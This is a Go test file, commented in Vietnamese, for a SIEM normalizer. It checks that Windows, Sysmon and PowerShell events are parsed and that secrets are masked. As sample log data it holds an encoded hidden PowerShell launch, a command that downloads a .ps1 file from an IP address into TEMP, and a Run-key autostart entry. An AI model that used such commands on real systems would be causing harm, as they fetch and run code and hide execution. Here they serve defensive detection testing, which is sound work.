package normalize_test

import (
	"net/netip"
	"strings"
	"testing"
	"time"

	"github.com/google/go-cmp/cmp"

	"github.com/duongbui234/siem-go/content"
	"github.com/duongbui234/siem-go/internal/normalize"
	"github.com/duongbui234/siem-go/internal/normalize/decl"
	"github.com/duongbui234/siem-go/internal/normalize/gate"
)

// windowsProcess là một sự kiện 4688 với dòng lệnh đã thoát XML, và phần EventData thêm.
func windowsProcess(cmdline, more string) string {
	return "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Security-Auditing'/>" +
		"<EventID>4688</EventID><TimeCreated SystemTime='2026-12-30T03:00:00.000Z'/><Channel>Security</Channel><Computer>WIN-01</Computer></System>" +
		"<EventData><Data Name='SubjectUserName'>an</Data><Data Name='NewProcessName'>C:\\tools\\tool.exe</Data>" +
		"<Data Name='CommandLine'>" + cmdline + "</Data>" + more + "<Data Name='ParentProcessName'>C:\\Windows\\explorer.exe</Data></EventData></Event>"
}

// TestProcess_WindowsXML_T39_T81 đi từ sự kiện XML thô tới bản ghi vào kho: cột lọc nhanh được điền, bí mật trong đoạn
// chữ của XML bị che, và không cách viết dòng lệnh nào làm chỗ che ăn qua thẻ khiến sự kiện thành không đọc được.
func TestProcess_WindowsXML_T39_T81(t *testing.T) {
	t.Parallel()
	src, err := content.Parsers.ReadFile("parsers/windows-security.yaml")
	if err != nil {
		t.Fatal(err)
	}
	program, err := decl.Compile(src)
	if err != nil {
		t.Fatal(err)
	}
	// Nguồn giả web01 khai parser sshd, nên chương trình cần thử được đặt vào tên đó.
	n := newNormalizer(t, normalize.WithParser(renamed{Program: program, name: "sshd"}))

	for _, tt := range []struct {
		name, cmdline, more string
		hidden              []string // chuỗi không được còn ở raw_data, ocsf_json hay unmapped_json
		cmd                 string   // process_cmd_line muốn thấy
	}{
		{name: "không có bí mật", cmdline: "tool.exe a &amp; b &lt;x", cmd: "tool.exe a & b <x"},
		{name: "nháy không đóng", cmdline: `tool.exe password="s3cret-one`, hidden: []string{"s3cret-one"}, cmd: `tool.exe password="***`},
		{name: "nháy viết thành thực thể", cmdline: "tool.exe --password &quot;s3cret two&quot; /q", hidden: []string{"s3cret two"}, cmd: `tool.exe --password "***" /q`},
		{name: "nháy viết thành tham chiếu số", cmdline: "&#34;tool.exe&#34; --password &#x22;s3cret four&#x22; /q", hidden: []string{"s3cret four"}, cmd: `"tool.exe" --password "***" /q`},
		{name: "khoá trước thẻ đóng", cmdline: "tool.exe token=", cmd: "tool.exe token="},
		{name: "nháy mở ngay trước thẻ đóng", cmdline: "tool.exe password='", cmd: "tool.exe password='"},
		{
			name: "trường tên là mật khẩu", cmdline: "tool.exe", more: "<Data Name='NewPassword'>s3cret-three</Data>",
			hidden: []string{"s3cret-three"}, cmd: "tool.exe",
		},
	} {
		res := process(t, n, record(t, envelope(t, "web01", 7, []byte(windowsProcess(tt.cmdline, tt.more)))))
		ev := res.Event
		if ev == nil {
			t.Fatalf("%s: %+v", tt.name, res)
		}
		c := ev.GetColumns()
		if ev.GetClassUid() != 1007 || ev.GetParseError() != "" || c.GetProcessCmdLine() != tt.cmd ||
			c.GetProcessName() != "tool.exe" || c.GetUserName() != "an" || c.GetDeviceHostname() != "WIN-01" {
			t.Errorf("%s: class %d error %q cmd %q name %q user %q host %q", tt.name, ev.GetClassUid(), ev.GetParseError(),
				c.GetProcessCmdLine(), c.GetProcessName(), c.GetUserName(), c.GetDeviceHostname())
		}
		all := string(ev.GetRawData()) + string(ev.GetOcsfJson()) + ev.GetUnmappedJson()
		for _, secret := range tt.hidden {
			if strings.Contains(all, secret) {
				t.Errorf("%s: %q còn trong sự kiện", tt.name, secret)
			}
		}
	}
}

// TestProcess_SysmonColumns: sự kiện tiến trình, mạng và DNS của Sysmon điền đúng cột mà câu tìm và luật đọc.
func TestProcess_SysmonColumns(t *testing.T) {
	t.Parallel()
	src, err := content.Parsers.ReadFile("parsers/sysmon.yaml")
	if err != nil {
		t.Fatal(err)
	}
	program, err := decl.Compile(src)
	if err != nil {
		t.Fatal(err)
	}
	samples, err := content.Parsers.ReadFile("parsers/samples/sysmon.ndjson")
	if err != nil {
		t.Fatal(err)
	}
	list, err := gate.ParseSamples(samples)
	if err != nil {
		t.Fatal(err)
	}
	n := newNormalizer(t, normalize.WithParser(renamed{Program: program, name: "sshd"}))
	var got, hashes []string
	for i, s := range list {
		ev := process(t, n, record(t, envelope(t, "web01", uint64(i), []byte(s.Line)))).Event
		c := ev.GetColumns()
		dst := ""
		if a, ok := netip.AddrFromSlice(c.GetDstIp()); ok {
			dst = a.Unmap().String()
		}
		got = append(got, strings.Join([]string{c.GetProcessName(), c.GetProcessCmdLine(), dst, c.GetDnsQuery(), c.GetDeviceHostname()}, " | "))
		hashes = append(hashes, c.GetFileSha256())
	}
	const ps, host = "powershell.exe", "WIN-01.corp.example"
	// Chỉ sự kiện 1 mang băm vào cột (ADR-0064): băm của tệp chạy, viết thường.
	first := "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
	last := "36687cceadf5fd8a8dba3ef733217e499e3e3aa94cb35cc1e3159cde950a9f2b"
	if diff := cmp.Diff([]string{first, "", "", "", "", "", "", last}, hashes); diff != "" {
		t.Errorf("cột file_sha256 (-muốn +được):\n%s", diff)
	}
	want := []string{
		ps + " | powershell.exe -nop -w hidden -enc SQBFAFgA |  |  | " + host,
		ps + " |  | 45.9.1.2 |  | " + host,
		"svchost.exe |  | 10.0.0.15 |  | " + host,
		ps + " |  |  |  | " + host,
		ps + " |  |  |  | " + host,
		ps + " |  |  | tai-ve.example.net | " + host,
		" |  |  |  | " + host,                                                 // mã sự kiện chưa có lớp (ADR-0050): trường nằm ở unmapped, không cột nào
		ps + " | powershell.exe -nop -w hidden -enc SQBFAFgA |  |  | " + host, // sự kiện 1 với Hashes đủ thuật toán
	}
	if diff := cmp.Diff(want, got); diff != "" {
		t.Errorf("cột sai (-muốn +được):\n%s", diff)
	}
}

// TestProcess_SysmonRegistryPassword_T39: mật khẩu tự đăng nhập viết vào registry không vào kho, còn giá trị khác, kể cả
// giá trị tên "password" ở khoá tự chạy, vẫn còn nguyên để luật đọc.
func TestProcess_SysmonRegistryPassword_T39(t *testing.T) {
	t.Parallel()
	src, err := content.Parsers.ReadFile("parsers/sysmon.yaml")
	if err != nil {
		t.Fatal(err)
	}
	program, err := decl.Compile(src)
	if err != nil {
		t.Fatal(err)
	}
	n := newNormalizer(t, normalize.WithParser(renamed{Program: program, name: "sshd"}))
	for i, tt := range []struct {
		name, target, value string
		hidden              bool
	}{
		{name: "mật khẩu tự đăng nhập", target: `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\DefaultPassword`, value: "s3cret-logon", hidden: true},
		{name: "bản dự phòng, viết hoa", target: `HKLM\...\WINLOGON\ALTDEFAULTPASSWORD`, value: "s3cret-alt", hidden: true},
		{name: "khoá tự chạy đặt tên password", target: `HKU\S-1-5-21\Software\Microsoft\Windows\CurrentVersion\Run\password`, value: `C:\Users\Public\x.exe`},
		{name: "giá trị khác của Winlogon", target: `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell`, value: "explorer.exe"},
	} {
		line := "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Sysmon'/>" +
			"<EventID>13</EventID><TimeCreated SystemTime='2026-12-30T03:00:00.000Z'/><Channel>Microsoft-Windows-Sysmon/Operational</Channel>" +
			"<Computer>WIN-01</Computer></System><EventData><Data Name='TargetObject'>" + tt.target + "</Data><Data Name='Details'>" + tt.value +
			"</Data></EventData></Event>"
		ev := process(t, n, record(t, envelope(t, "web01", uint64(i), []byte(line)))).Event
		if ev.GetClassUid() != 201002 || ev.GetParseError() != "" {
			t.Fatalf("%s: class %d, error %q", tt.name, ev.GetClassUid(), ev.GetParseError())
		}
		all := string(ev.GetRawData()) + string(ev.GetOcsfJson()) + ev.GetUnmappedJson()
		// JSON viết mỗi dấu \ thành hai, nên so phần đuôi của đường dẫn.
		tail := tt.value[strings.LastIndexByte(tt.value, '\\')+1:]
		if got := !strings.Contains(all, tail); got != tt.hidden {
			t.Errorf("%s: che = %t, muốn %t", tt.name, got, tt.hidden)
		}
	}
}

// scriptBlock là một sự kiện 4104 (PowerShell Script Block Logging) với đoạn script đã thoát XML đặt vào ScriptBlockText.
func scriptBlock(script string) string {
	return "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-PowerShell'/>" +
		"<EventID>4104</EventID><TimeCreated SystemTime='2026-12-30T03:00:00.000Z'/><Channel>Microsoft-Windows-PowerShell/Operational</Channel>" +
		"<Computer>WIN-01</Computer></System><EventData><Data Name='ScriptBlockText'>" + script + "</Data>" +
		"<Data Name='ScriptBlockId'>5d0c1b2a</Data></EventData></Event>"
}

// TestTrial_PowerShellScript_T39 đi qua đúng đường của normalizer với parser windows (thứ mẫu Fluent Bit khai): nội dung
// script của sự kiện 4104 nằm ở unmapped để tìm được, và những cách viết mật khẩu quen của PowerShell bị che ở cả ba chỗ
// lưu (dòng gốc, ocsf_json, unmapped). Che chạy trên XML thô, nên mỗi ca cũng đòi sự kiện vẫn đọc được: chỗ che không
// được ăn qua thẻ. Ca "biến và biểu thức" đòi ngược lại: thứ không phải bí mật phải còn nguyên để điều tra đọc được.
func TestTrial_PowerShellScript_T39(t *testing.T) {
	t.Parallel()
	src, err := content.Parsers.ReadFile("parsers/windows.yaml")
	if err != nil {
		t.Fatal(err)
	}
	for _, tt := range []struct {
		name, script string
		hidden, kept []string
	}{
		{
			name: "nội dung script tìm được", script: "Invoke-WebRequest http://203.0.113.9/a.ps1 -OutFile $env:TEMP\\a.ps1",
			kept: []string{"Invoke-WebRequest", "203.0.113.9"},
		},
		{
			name: "phép gán, bước che chung", script: "$password = \"s3cret-gan\"\n$apiKey='s3cret-khoa'",
			hidden: []string{"s3cret-gan", "s3cret-khoa"},
		},
		{
			name: "một dấu gạch, không nháy", script: "New-Thing -Name an -Password s3cret-tran -Force",
			hidden: []string{"s3cret-tran"}, kept: []string{"-Force"},
		},
		{
			name:   "một dấu gạch, nháy viết thẳng và thành thực thể",
			script: "Connect-Thing -Password \"s3cret thang\" -Token &apos;s3cret-don&apos; -ApiKey &quot;s3cret kep&quot; -Quiet",
			hidden: []string{"s3cret thang", "s3cret-don", "s3cret kep"}, kept: []string{"-Quiet"},
		},
		{
			name: "ConvertTo-SecureString", script: "ConvertTo-SecureString &quot;s3cret-secure&quot; -AsPlainText -Force; " +
				"ConvertTo-SecureString -String 's3cret-ba' -AsPlainText",
			hidden: []string{"s3cret-secure", "s3cret-ba"}, kept: []string{"-AsPlainText"},
		},
		{
			name: "biến và biểu thức", script: "Set-Thing -Password $cred -Token (Get-Secret x) -Secret -Verbose",
			kept: []string{"$cred", "Get-Secret", "-Verbose"},
		},
	} {
		got, err := normalize.Trial(t.Context(), src, time.UTC, time.Date(2026, 12, 30, 12, 0, 0, 0, time.UTC),
			[][]byte{[]byte(scriptBlock(tt.script))})
		if err != nil {
			t.Fatalf("%s: %v", tt.name, err)
		}
		ev := got[0].Event
		if ev == nil || ev.GetParseError() != "" || ev.GetClassUid() != 0 || ev.GetColumns().GetDeviceHostname() != "WIN-01" ||
			!strings.Contains(ev.GetUnmappedJson(), `"ScriptBlockText"`) {
			t.Fatalf("%s: sự kiện sai: %+v", tt.name, ev)
		}
		all := string(ev.GetRawData()) + string(ev.GetOcsfJson()) + ev.GetUnmappedJson()
		for _, secret := range tt.hidden {
			if strings.Contains(all, secret) {
				t.Errorf("%s: %q còn trong sự kiện", tt.name, secret)
			}
		}
		for _, keep := range tt.kept {
			if !strings.Contains(ev.GetUnmappedJson(), keep) {
				t.Errorf("%s: %q không còn ở unmapped: %s", tt.name, keep, ev.GetUnmappedJson())
			}
		}
	}
}
